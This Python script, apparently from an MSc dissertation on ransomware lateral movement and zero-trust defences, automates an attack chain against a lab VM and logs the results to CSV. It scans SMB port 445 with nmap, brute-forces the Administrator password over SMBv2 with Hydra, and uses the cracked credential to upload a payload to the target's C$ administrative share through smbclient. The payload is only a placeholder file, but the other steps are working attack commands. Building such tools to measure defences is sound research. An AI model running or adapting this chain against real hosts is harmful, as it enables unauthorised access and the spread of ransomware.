import os
import time
import csv
import subprocess

# Author: Precious Ebuka Okeke
# Project: MSc Dissertation - Ransomware Lateral Movement / ZTA
# Date: April 2026
# Notes: Target VMs must have firewall disabled for baseline testing.

VICTIM_1 = "10.0.0.10"  # Target IP for Topology B
TARGET_PORT = "445"
ADMIN_USER = "Administrator"
DICT_FILE = "passwords.txt"
PAYLOAD = "payload.txt"

def init_csv():
    file_exists = os.path.isfile('simulation_results.csv')
    with open('simulation_results.csv', mode='a', newline='') as f:
        writer = csv.writer(f)
        if not file_exists:
            writer.writerow(["Run_ID", "Target_IP", "Port_Visibility", "Time_to_Compromise(s)", "Block_Rate", "Failed_Auth_Attempts"])

def run_recon(target):
    print(f"\n[*] [Phase 1] Probing {target} on port {TARGET_PORT}...")
    # -Pn flag added to bypass Zero Trust ICMP ping drops
    cmd = ["nmap", "-Pn", "-p", TARGET_PORT, target]
    try:
        res = subprocess.run(cmd, capture_output=True, text=True, timeout=10)
        if "open" in res.stdout.lower():
            print("[+] Port 445 is OPEN. Target is exposed.")
            return "Open"
        else:
            print("[-] Port 445 closed or filtered.")
            return "Closed"
    except subprocess.TimeoutExpired:
        print("[!] Scan timed out. Check VM network adapter.")
        return "Timeout"

def brute_force_smb(target):
    print(f"\n[*] [Phase 2] Firing Hydra against SMBv2...")
    cmd = ["hydra", "-l", ADMIN_USER, "-P", DICT_FILE, target, "smb2"]
    try:
        res = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
        out = res.stdout
        if "1 valid password found" in out.lower() or ("login:" in out.lower() and "password:" in out.lower()):
            print("[+] Success! Network boundary breached.")
            for line in out.split('\n'):
                if "login:" in line and "password:" in line:
                    found_pwd = line.split("password:")[1].strip()
                    return found_pwd
            return None
        else:
            print("[-] Hydra failed to crack the credential.")
            return None
    except subprocess.TimeoutExpired:
        print("[!] Hydra took too long (timeout).")
        return None

def drop_ransomware(target, user, pwd):
    print(f"\n[*] [Phase 3] Pushing payload to C$ Share...")
    cmd = [
        "smbclient",
        f"//{target}/C$",
        "-U", f"{user}%{pwd}",
        "-c", f"put {PAYLOAD}"
    ]
    try:
        res = subprocess.run(cmd, capture_output=True, text=True, timeout=20)
        out = res.stdout.lower() + res.stderr.lower()
        if "putting file" in out or "nt_status_ok" in out:
            print(f"[+] PAYLOAD DELIVERED -> {target}\\C$")
            return True
        else:
            print("[-] Transfer blocked by target OS.")
            return False
    except subprocess.TimeoutExpired:
        print("[!] Connection dropped during file transfer.")
        return False

def log_results(run_id, target_ip, port_visibility, time_to_compromise, block_rate, failed_attempts):
    with open('simulation_results.csv', mode='a', newline='') as f:
        writer = csv.writer(f)
        writer.writerow([run_id, target_ip, port_visibility, time_to_compromise, block_rate, failed_attempts])

def main():
    print("==================================================")
    print("   Automated Ransomware Propagation Simulator")
    print("==================================================")
    init_csv()
    start_time = time.time()

    port_visibility = "Closed"
    block_rate = 1
    failed_attempts = 1
    payload_delivered = False

    visibility = run_recon(VICTIM_1)
    port_visibility = visibility

    cracked_credential = None
    if visibility == "Open":
        cracked_credential = brute_force_smb(VICTIM_1)
    else:
        print("\n[!] Target hidden. Aborting attack chain.")

    if cracked_credential:
        failed_attempts = 0
        payload_delivered = drop_ransomware(VICTIM_1, ADMIN_USER, cracked_credential)
        if payload_delivered:
            block_rate = 0
    elif visibility == "Open":
        print("\n[!] Missing credentials. Cannot move laterally.")

    end_time = time.time()
    time_to_compromise = round(end_time - start_time, 2)

    try:
        with open('simulation_results.csv', 'r') as f:
            run_id = sum(1 for _ in f)
    except FileNotFoundError:
        run_id = 1

    log_results(run_id, VICTIM_1, port_visibility, time_to_compromise, block_rate, failed_attempts)
    print(f"\n[+] Simulation finished in {time_to_compromise}s. Data safely logged as Run {run_id}!")

if __name__ == "__main__":
    main()
